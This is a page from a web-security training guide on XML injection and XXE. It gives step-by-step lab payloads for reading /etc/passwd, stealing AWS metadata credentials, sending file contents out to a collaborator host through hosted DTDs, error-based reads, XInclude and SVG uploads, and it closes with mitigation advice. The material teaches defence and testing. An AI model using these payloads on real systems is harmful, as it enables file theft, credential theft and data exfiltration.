[Home](../README.md) / [All topics](README.md) / Injection

# XML injection and XXE

> **In plain words:** A crafted XML message makes the server read files or contact other systems.

XML has an old party trick: "before you read this letter, go and fetch that file and paste it here." Many servers still do it, for anyone who asks. You can guess what we're going to ask for.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [XML basics](#xml-basics) · [Labs](#labs) · [More places to look](#more-places-to-look) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (9)</b></summary>

1. [Read files](#lab-read-files)
2. [Reach internal systems (SSRF)](#lab-reach-internal-systems-ssrf)
3. [Blind XXE with an external server](#lab-blind-xxe-with-an-external-server)
4. [Blind XXE with parameter entities](#lab-blind-xxe-with-parameter-entities)
5. [Send data to your server](#lab-send-data-to-your-server)
6. [Read data through an error message](#lab-read-data-through-an-error-message)
7. [Reuse a DTD already on the server](#lab-reuse-a-dtd-already-on-the-server)
8. [XInclude](#lab-xinclude)
9. [XXE through an image upload](#lab-xxe-through-an-image-upload)

</details>

## So, what is it?

**XML injection** changes the XML an app processes, to alter its behaviour or read data. The best-known form is **XML external entity (XXE) injection**: the attacker's XML tells the parser to load a file or an address.

## Impact: why should you care?

That little party trick can cost a lot:

- Files on the server are read, including passwords and keys.
- The server contacts internal systems for the attacker (SSRF).
- Cloud credentials are stolen.
- Very large or nested XML can crash the service.
- In rare setups, commands can run.

## XML basics

- **XML** stores and transfers data in tags, in a tree structure. JSON has replaced it in many places.
- **Entities** are placeholders. For example, `&lt;` stands for `<`.
- A **DTD** describes the structure of a document. It is declared with `DOCTYPE`.
- **Custom entities** are defined in the DTD.
- **External entities** load their value from a file or URL using the `SYSTEM` keyword.

**XML injection** changes the XML an app processes, to alter its behaviour or read data.

## Labs

Take the first lab slowly. Once it makes sense, the rest are variations.

Most of these labs use the **Check stock** request, which sends this XML:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck><productId>381</productId><storeId>1</storeId></stockCheck>
```

### Lab: Read files

**Your goal:** Read `/etc/passwd`.

**The method:** Define an entity that points to the file, then use it where the reply repeats your input.

**Let's do it, step by step**

1. Click **Check stock** and send the request to Repeater.
2. Add a `DOCTYPE` line and replace the product number with `&xxe;`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

3. The error "Invalid product ID" is followed by the file.

### Lab: Reach internal systems (SSRF)

**Your goal:** Steal the server's cloud key.

**The method:** Point the entity at the AWS metadata address, which only the server can reach.

**Let's do it, step by step**

1. Add this line and use `&xxe;` as the product ID:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
```

2. The reply shows a folder name. Add it to the URL and send again.
3. Repeat until you reach:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

4. The reply contains the `SecretAccessKey`.

### Lab: Blind XXE with an external server

**Your goal:** Prove XXE when nothing is shown.

**The method:** If the server looks up your domain, it processed your entity.

**Let's do it, step by step**

1. Add this line and use `&xxe;` as the product ID:

```xml
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://YOUR-COLLABORATOR"> ]>
```

2. Poll **Collaborator**. DNS and HTTP requests confirm it.

### Lab: Blind XXE with parameter entities

**Your goal:** Do the same when normal entities are blocked.

**The method:** A parameter entity (`%`) is used inside the `DOCTYPE`, so you don't touch the product ID.

**Let's do it, step by step**

1. Add this line and leave the rest unchanged:

```xml
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://YOUR-COLLABORATOR"> %xxe; ]>
```

2. Poll **Collaborator**.

### Lab: Send data to your server

**Your goal:** Receive the contents of `/etc/hostname`.

**The method:** Your own DTD reads the file and puts it in a URL that the server then visits.

**Let's do it, step by step**

1. On the exploit server, host this DTD:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```

2. Copy its URL and add this to the stock check:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

3. Poll **Collaborator**. The HTTP request contains the file after `?x=`.

**What each part does:** `file` holds the contents, `eval` creates `exfil`, and `exfil` visits the URL.

### Lab: Read data through an error message

**Your goal:** Read `/etc/passwd` from an error.

**The method:** Ask for a file that doesn't exist and use the secret as its name. The error repeats the name.

**Let's do it, step by step**

1. Host this DTD:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

2. Load it from the stock check, as in the previous lab.
3. Read the file in the error message.

### Lab: Reuse a DTD already on the server

**Your goal:** Read `/etc/passwd` when outgoing connections are blocked.

**The method:** Load a DTD that is already on the server and redefine one of its entities with the error trick.

**Let's do it, step by step**

1. Add this to the stock check:

```xml
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

2. Send it and read the file in the error.

**What each part does:** `local_dtd` loads the existing file, and `ISOamso` is an entity from it that you replace.

### Lab: XInclude

**Your goal:** Read `/etc/passwd` when you control only one value.

**The method:** The server puts your value inside its own XML, for example a SOAP message. You can't add a `DOCTYPE`, but XInclude works anywhere.

**Let's do it, step by step**

1. Send the **Check stock** request to Repeater. The body is not XML.
2. Replace the product ID with this, URL-encoded:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

3. The error contains the file.

**SOAP** is an XML message with an envelope, a header and a body. It can run over HTTP or SMTP.

### Lab: XXE through an image upload

**Your goal:** Read the server's host name.

**The method:** An SVG image is XML. The server reads it to create your avatar.

**Let's do it, step by step**

1. Save this as `image.svg`:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

2. Post a comment with it as your avatar.
3. Open the avatar. The host name is drawn in the image. Submit it.

## More places to look

- **Hidden XML:** try `%26entity;` in a normal value. "Entities are not allowed" shows that an XML parser is in use.
- **Changed content type:** some apps that expect form data also accept XML. Send both and compare:

```http
POST /action HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

```http
POST /action HTTP/1.0
Content-Type: text/xml
Content-Length: 52

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

- **Running commands:** rarely possible. PHP needs the `expect` extension:

```xml
<!ENTITY xxe SYSTEM "expect://id">
```

## Mitigation: how do we fix it?

The fix is refreshingly simple:

- Disable external entities in the XML parser.
- Disable DTDs (`DOCTYPE`) completely if they are not needed.
- Validate XML input and reject external entity declarations.
- Use JSON where possible.
- Run the parser with the least privileges.
- Block unnecessary outgoing connections.
- Keep XML libraries updated.

---

### Before you go

Entities inside entities inside entities. If your head is spinning, that's normal. The next page is much shorter.

Previous: [OS command injection](11-os-command-injection.md) | Next: [XPath injection](13-xpath-injection.md)
